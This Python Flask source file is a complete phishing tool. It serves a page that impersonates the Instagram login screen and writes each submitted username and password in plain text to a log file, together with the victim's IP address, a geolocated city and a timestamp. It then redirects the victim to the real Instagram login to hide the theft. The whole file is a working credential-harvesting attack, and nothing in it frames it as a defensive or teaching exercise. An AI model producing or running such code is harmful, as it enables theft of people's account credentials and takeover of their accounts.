from flask import Flask, render_template_string, request, redirect
from datetime import datetime
import os
import requests

app = Flask(__name__)

LOG_FILE = "logs/credentials.txt"

def get_geolocation(ip):
    try:
        response = requests.get(f'https://ipinfo.io/{ip}/json')
        data = response.json()
        location = data.get('city', 'Unknown') + ', ' + data.get('region', 'Unknown')
        return location
    except Exception as e:
        return 'Unknown Location'

login_html = """
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Instagram</title>
  <style>
    body { font-family: Arial; background: #fafafa; display: flex; justify-content: center; align-items: center; height: 100vh; }
    .login-box { background: white; padding: 40px; border: 1px solid #dbdbdb; }
    input { display: block; margin: 10px 0; width: 100%; padding: 10px; border: 1px solid #ccc; }
    button { background: #3897f0; color: white; padding: 10px; border: none; width: 100%; }
  </style>
</head>
<body>
  <div class="login-box">
    <h2 style="text-align:center;">Instagram</h2>
    <form method="POST">
      <input name="username" type="text" placeholder="Phone number, username, or email" required>
      <input name="password" type="password" placeholder="Password" required>
      <button type="submit">Log In</button>
    </form>
  </div>
</body>
</html>
"""

@app.route("/", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        username = request.form.get("username")
        password = request.form.get("password")
        ip = request.remote_addr
        location = get_geolocation(ip)
        time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

        with open(LOG_FILE, "a") as file:
            file.write(f"[{time}] IP: {ip} | USERNAME: {username} | PASSWORD: {password} | LOCATION: {location}\n")

        return redirect("https://www.instagram.com/accounts/login/")

    return render_template_string(login_html)

if __name__ == "__main__":
    if not os.path.exists("logs"):
        os.makedirs("logs")
    app.run(host="127.0.0.1", port=5000)
